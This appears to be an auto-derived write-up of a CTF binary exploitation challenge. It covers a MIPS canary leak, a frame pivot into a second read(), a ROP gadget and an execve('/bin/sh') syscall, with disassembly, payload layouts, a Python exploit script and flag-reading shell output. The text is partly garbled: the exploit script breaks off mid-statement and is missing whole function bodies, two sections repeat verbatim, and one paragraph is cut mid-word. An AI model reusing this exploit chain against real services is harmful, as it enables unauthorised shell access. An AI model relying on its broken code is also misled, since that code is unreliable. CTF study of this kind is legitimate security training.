# PWN#Beta — MIPS o32 canary leak into a read() frame clobber

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0638A42C4E0FF68`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWNBETA.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNBETA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#Beta — 192 points. Get a shell on the remote host and read the flag. The handout is a 32-bit little-endian MIPS (o32) vault binary. The service prints Enter your name: , greets the name back with printf("Hello, %s", buf), prints Leave a message for the vault keeper: , reads a second buffer and answers Message received. before looping. The flag lives in /flag/flag.txt on the host.

## Concept

PWN#Beta — 192 points. Get a shell on the remote host and read the flag. The handout is a 32-bit little-endian MIPS (o32) vault binary. The service prints Enter your name: , greets the name back with printf("Hello, %s", buf), prints Leave a message for the vault keeper: , reads a second buffer and answers Message received. before looping. The flag lives in /flag/flag.txt on the host.

## Objective

Reproduce the documented solution for PWN#Beta — MIPS o32 canary leak into a read() frame clobber and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The binary
- The vulnerable function
- Leak: overwriting the canary's NUL
- 2. Payload 1 — steer the epilogue into the second read

## Tools

netcat, python, strings, file

## Phases

### analysis: The binary

vault is ELF 32-bit LSB executable, MIPS, MIPS32 rel2, statically linked, stripped, type EXEC (no PIE, image at 0x400000), entry 0x401140. GNU_STACK is RW, so the stack is NX. The canary is a 4-byte guard read through gp-0x7fe0 and stored at fp+0x5c. The attachment cannot be executed locally, which is why every address below was measured on the live service instead of under qemu-mipsel. The entry point is a self-decrypting stub: 0xc8ac9672 is unmapped, so qemu-mipsel-static ./vault dies on the f

**Expected:** 0x401140  lui   $t1, 0x4a
0x401144  addiu $t1, $t1, 0x300
0x401148  lw    $t0, ($t1)          ; file value 0x8ac3f100
0x40114c  lui   $t2, 0x426f
0x401150  ori   $t2, $t2, 0x6772
0x401154  xor   $t3, $t0, $t2       ; 0x8ac3f100 ^ 0x426f6772 = 0xc8ac9672
0x401158  jr    $t3

### analysis: The vulnerable function

Both reads go to the same 64-byte stack buffer at fp+0x1c: The name read is one byte longer than the buffer. The message read is 36 bytes longer than the buffer, so the canary has to be preserved — but the epilogue reloads $fp from the frame, which means the pivot target is attacker-controlled as well.

**Expected:** 0x400a90  addiu $sp, $sp, -0x68
0x400a9c  move  $fp, $sp
0x400aa0  sw    $gp, 0x10($sp)              ; $gp saved at fp+0x10
0x400ac8  bal   0x409590                    ; printf("Enter your name: ")
0x400ad0  lw    $gp, 0x10($fp)
0x400ad8  addiu $a2, $zero, 0x41            ; 65 bytes
0x400ae4  read(0, fp+0x1c, 0x41)            ; buf = fp+0x1c, size 64
0x400af8  addiu $v0, $fp, 0x1c
0x400b10  bal   0x409590                    ; printf("Hello, %s", buf)  -- no width, no NUL added
0x400b18  printf("\nLeave a message for the vault keeper: ")
0x400b3c  lw    $gp, 0x10($fp)
0x400b44  addiu $a2, $zero, 0x64            ; 100 bytes
0x400b50  read(0, fp+0x1c, 0x64)
0x400b60  puts("Message received.")
0x400b84  lw    $v0, -0x7fe0($gp)           ; canary check
0x400b88  lw    $v1, 0x5c($fp)
0x400b90  beq   $v1, $v0, 0x400ba8
0x400ba8  move  $sp, $fp ; lw $ra,0x64($sp) ; lw $fp,0x60($sp) ; addiu $sp,0x68 ; jr $ra

### analysis: Leak: overwriting the canary's NUL

The canary's low byte is 0x00, so a 64-byte name would stop %s exactly at the canary. Sending 65 bytes puts the trailing \n (0x0a) on top of that 0x00, and printf keeps walking the stack: 3 remaining canary bytes, the saved $fp, then 3 bytes of the saved $ra until the 0x00 in 0x00400c28 ends the string. The reply therefore carries exactly 10 bytes of stack data past the A run (a 300-byte name probe, so the 65th byte is A and not the newline): so canary = 00 || bytes[0:3], main_fp = bytes[3:7], s

**Expected:** 300B resp: b'Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xfc\xad\xc58\x0c\x80@(\x0c@\nLeave a message for the vault keeper:' len 139
...
leak: canary=0060ec55 main_fp=0x40800c38 saved_ra=0x400c28 buf=0x40800bec

### analysis: 2. Payload 1 — steer the epilogue into the second read

The message read accepts 100 bytes, so the canary, $fp and $ra are all writable: 0x400b3c is lw $gp,0x10($fp) ; read(0, $fp+0x1c, 100). With $fp = buf+0x14 the $gp load hits our planted word at buf+0x24 and the read lands at buf+0x30.

**Expected:** buf+0x24  0x4a9370     the $gp value the resumed code will load from *(fp+0x10)
buf+0x40  canary
buf+0x44  buf+0x14     saved $fp
buf+0x48  0x400b3c     saved $ra

### analysis: 3. Payload 2 — read() overwrites its own frame

At 0x400b50 the stack pointer is buf+0x4c, so read()'s 0x18-byte frame covers buf+0x34 .. buf+0x4b, with $s0/$s1/$s2/$ra at buf+0x3c/0x40/0x44/0x48. The destination buf+0x30 overlaps that frame: the 100 bytes we send are written over the saved registers that read() is about to pop. When it returns it loads our $ra and continues with $sp = buf+0x4c, never reaching the canary check at 0x400b7c.

**Expected:** buf+0x30  "/bin/sh\0"        <- also $a0 later
buf+0x3c  buf+0x30, 0        <- argv = ["/bin/sh", NULL]
buf+0x48  0x433328           <- read()'s $ra = argument gadget

### analysis: 4. Argument gadget -> bare syscall

The gadget at file 0x4337a8 (runtime 0x433328) builds a full syscall frame from $sp: Payload 2 fills $v0 = 4011 (o32 NR_execve), $a0 = buf+0x30, $a1 = buf+0x3c, $a2 = 0, and $t9 = 0x400394 — a bare syscall instruction inside the application region, so it needs no libc shift.

**Expected:** 0x4337a8  lw   $v0, 0x44($sp)
0x4337ac  lw   $a2, 0x38($sp)
0x4337b0  lw   $a1, 0x3c($sp)
0x4337b4  lw   $a0, 0x40($sp)
0x4337b8  lw   $t9, 0x28($sp)
0x4337c8  jalr $t9

### exploitation: Exploit code

Self-contained version of the final script (pwn_final.py leak helpers + exp13.py + getflag.py, logic unchanged).

```python
#!/usr/bin/env python3
# PWN#Beta - MIPS o32 static, NX stack, 4-byte canary, non-PIE at 0x400000.
# 1) 65-byte name read overwrites the canary's NUL -> printf("Hello, %s") leaks
#    canary[1..3], saved $fp and saved $ra.
# 2) 100-byte message read: $fp = buf+0x14, $ra = 0x400b3c, gp cell at buf+0x24.
#    The resumed code does lw $gp,0x10($fp) then read(0, $fp+0x1c, 100) -> buf+0x30.
# 3) That read lands on read()'s own saved registers, so its epilogue returns into
#    the argument gadget 0x433328 -> bare syscall at 0x400394 -> execve("/bin/sh").
import socket, struct, time

HOST, PORT = '{target_ip}', 5005

SITE2   = 0x400B3C            # lw $gp,0x10($fp); read(0, $fp+0x1c, 100)
SYSCALL = 0x400394            # bare `syscall` (app region, delta 0)
GAD     = (0x4337A8 - 0x480)  # lw $v0,0x44(sp); $a2,0x38; $a1,0x3c; $a0,0x40; $t9,0x28; jalr $t9
GP_R    = 0x4A9370            # $gp value the remote application actually uses
WRITE, READ_S, OPEN, EXECVE = 4004, 4003, 4005, 4011

# geometry: F1 = buf+0x14  ->  read lands at W = buf+0x30
# read epilogue: $sp = buf+0x4c; slots inside p2 (index = abs - 0x30)
IDX_S0, IDX_S1, IDX_S2, IDX_RA = 0x3c - 0x30, 0x40 - 0x30, 0x44 - 0x30, 0x48 - 0x30
# GAD frame, $sp = buf+0x4c:
I_T9 = 0x28 + 0x4c - 0x30
I_A2 = 0x38 + 0x4c - 0x30
I_A1 = 0x3c + 0x4c - 0x30
I_A0 = 0x40 + 0x4c - 0x30
I_V0 = 0x44 + 0x4c - 0x30
STR, ARGV = 0, 12          # p2 indices for "/bin/sh" and argv array

def conn():
    s = socket.create_connection((HOST, PORT), 15)
    s.settimeout(4)
    return s

def drain(s, t=0.5, extra=0.35):
    time.sleep(t)
    out = b''
    s.settimeout(extra)
    while True:
        try:
            r = s.recv(4096)
        except Exception:
            break
        if not r:
            break
        out += r
    return out

def leak():
    """return (sock, canary4, main_fp, buf_abs, junk_after_prompt)"""
    last = None
    for _ in range(8):
        try:
            s = conn()
        except Exception as e:
            last = e; time.sleep(1); continue
        head = drain(s, 0.35)
        if b'name' not in head.lower():
            s.close(); continue
        s.sendall(b'A' * 64 + b'\n')
        d = drain(s, 0.5)
        i = d.find(b'Hello, ')
        if i  arg gadget
    struct.pack_into(''
            break
        o += r
    for f in follow:
        try:
            s.sendall(f.encode() if isinstance(f, str) else f)
        except Exception:
            o += b''
            break
        try:
            o += s.recv(4096)
        except Exception:
            pass
    print('%-30s dt=%4.1f -> %r' % (label, time.time() - t0, o[-150:]))
    try:
        s.close()
    except Exception:
        pass
    return o

if __name__ == '__main__':
    B = 0x40800bec          # stable leaked buf on this target
    W = B + 0x30
    run('FLAG', EXECVE, W + STR, W + ARGV, 0,
        follow=['cat /flag/flag.txt\n', 'echo DONE\n'])
```

### analysis: Result

Root shell reached; /flag is a directory containing flag.txt (38 bytes): The first line is cut at ...; the full listing continues with .. and r-xr-xr-x 1 root root 683848 Oct 13 18:42 vault. Final run, reproduced on a second fresh connection with the same output: The leading Message received. is vuln()'s own puts from the first payload; everything after it is the shell.

**Expected:** FLAG                           dt= 7.4 -> b'total 680\ndrwxr-xr-x 1 root root   4096 Oct 14 00:11 .\n...'
FLAG                           dt= 8.4 -> b'60 Oct 14 00:11 .\ndrwxr-xr-x 1 root root 4096 Oct 14 00:11 ..\n-r--r--r-- 1 root root   38 Oct 14 00:11 flag.txt\n/proc/kpageflags\n/flag\n/flag/flag.txt\n'
...
FLAG                           dt= 6.5 -> b'Message received.\<REDACTED_FLAG>\nDONE\n'
FLAG                           dt= 6.6 -> b'Message received.\<REDACTED_FLAG>\nDONE\n'

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWNBETA.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNBETA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
